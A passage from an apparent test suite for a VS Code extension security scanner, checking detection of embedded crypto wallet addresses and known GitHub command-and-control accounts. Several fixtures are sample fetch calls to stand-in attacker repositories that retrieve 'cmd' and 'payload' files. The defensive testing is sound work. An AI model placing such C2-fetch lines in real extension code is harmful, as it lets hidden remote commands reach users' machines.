    expect(findings).toHaveLength(0);
  });

  it("detects wallets in non-allowlisted extensions", () => {
    const contents = makeContentsWithPublisher(
      {
        "extension.js": `const eth = "0x742d35Cc6634C0532925a3b844Bc9e7595f8fE42";`,
      },
      "unknown",
      "suspicious",
    );
    const allowlist = new Set(["JuanBlanco.solidity"]);

    const findings = checkWallets(contents, new Set(), allowlist);

    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("CRYPTO_WALLET_DETECTED");
  });

  it("detects wallets when allowlist is undefined", () => {
    const contents = makeContentsWithPublisher(
      {
        "extension.js": `const eth = "0x742d35Cc6634C0532925a3b844Bc9e7595f8fE42";`,
      },
      "unknown",
      "extension",
    );

    const findings = checkWallets(contents, new Set(), undefined);

    expect(findings).toHaveLength(1);
  });
});

describe("checkWallets SOL validation", () => {
  it("filters out JS identifiers that match SOL pattern", () => {
    const contents = makeContents({
      "extension.js": `
        vscode.languages.registerDocumentSemanticTokensProvider();
        const handler = DidChangeConfigurationNotification2;
      `,
    });

    const findings = checkWallets(contents, new Set());

    // Should not flag any of these as SOL wallets
    expect(findings).toHaveLength(0);
  });

  it("detects real Solana addresses with digits distributed", () => {
    const contents = makeContents({
      "extension.js": `const wallet = "FvGoyLXBSPu2pwx788zuWdCtWX7Hy9mwk";`,
    });

    const findings = checkWallets(contents, new Set());

    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["currency"]).toBe("SOL");
  });
});

describe("checkGithubC2", () => {
  it("returns empty when githubC2Accounts is empty", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://github.com/evil/repo")',
    });

    const findings = checkGithubC2(contents, new Set());
    expect(findings).toHaveLength(0);
  });

  it("detects github.com/{account}/ pattern", () => {
    const contents = makeContents({
      "extension.js": 'const url = "https://github.com/eviluser/c2repo/raw/main/cmd.txt";',
    });

    const findings = checkGithubC2(contents, new Set(["eviluser"]));
    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("KNOWN_GITHUB_C2");
    expect(findings[0]?.severity).toBe("critical");
    expect(findings[0]?.metadata?.["account"]).toBe("eviluser");
    expect(findings[0]?.metadata?.["matched"]).toBe("github.com/eviluser/");
  });

  it("detects api.github.com/repos/{account}/ pattern", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://api.github.com/repos/eviluser/c2/contents/cmd")',
    });

    const findings = checkGithubC2(contents, new Set(["eviluser"]));
    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["matched"]).toBe("api.github.com/repos/eviluser/");
  });

  it("detects raw.githubusercontent.com/{account}/ pattern", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://raw.githubusercontent.com/eviluser/c2/main/payload")',
    });

    const findings = checkGithubC2(contents, new Set(["eviluser"]));
    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["matched"]).toBe("raw.githubusercontent.com/eviluser/");
  });

  it("does not match unlisted accounts", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://github.com/legitimateuser/repo")',
    });

    const findings = checkGithubC2(contents, new Set(["eviluser"]));
    expect(findings).toHaveLength(0);
  });

  it("does not match partial account names", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://github.com/eviluserbot/repo/")',
    });

    // Trailing slash in pattern prevents partial match:
    // pattern is "github.com/eviluser/" but content has "github.com/eviluserbot/"
    const findings = checkGithubC2(contents, new Set(["eviluser"]));
    expect(findings).toHaveLength(0);
  });

  it("checks known GitHub C2 references regardless of file extension", () => {
    const contents = makeContents({
      "image.png": "https://github.com/eviluser/c2repo/",
    });

    const findings = checkGithubC2(contents, new Set(["eviluser"]));
    expect(findings).toMatchObject([{ id: "KNOWN_GITHUB_C2", location: { file: "image.png" } }]);
  });

  it("reports correct line number", () => {
    const contents = makeContents({
      "extension.js": [
        "// line 1",
        "// line 2",
        'const url = "https://github.com/eviluser/c2repo/";',
      ].join("\n"),
    });

    const findings = checkGithubC2(contents, new Set(["eviluser"]));
    expect(findings).toHaveLength(1);
    expect(findings[0]?.location?.line).toBe(3);
  });

  it("produces one finding per account per file", () => {
    const contents = makeContents({
      "extension.js": [
        'fetch("https://github.com/eviluser/repo1/");',
        'fetch("https://api.github.com/repos/eviluser/repo2/");',
        'fetch("https://raw.githubusercontent.com/eviluser/repo3/main/f");',
      ].join("\n"),
    });

    // The break ensures only the first matching pattern
    // produces a finding per account per file
    const findings = checkGithubC2(contents, new Set(["eviluser"]));
    expect(findings).toHaveLength(1);
  });

  it("detects multiple accounts in the same file", () => {
    const contents = makeContents({
      "extension.js": [
        'fetch("https://github.com/attacker1/c2/");',
        'fetch("https://github.com/attacker2/c2/");',
      ].join("\n"),
    });

    const findings = checkGithubC2(contents, new Set(["attacker1", "attacker2"]));
    expect(findings).toHaveLength(2);
  });
});
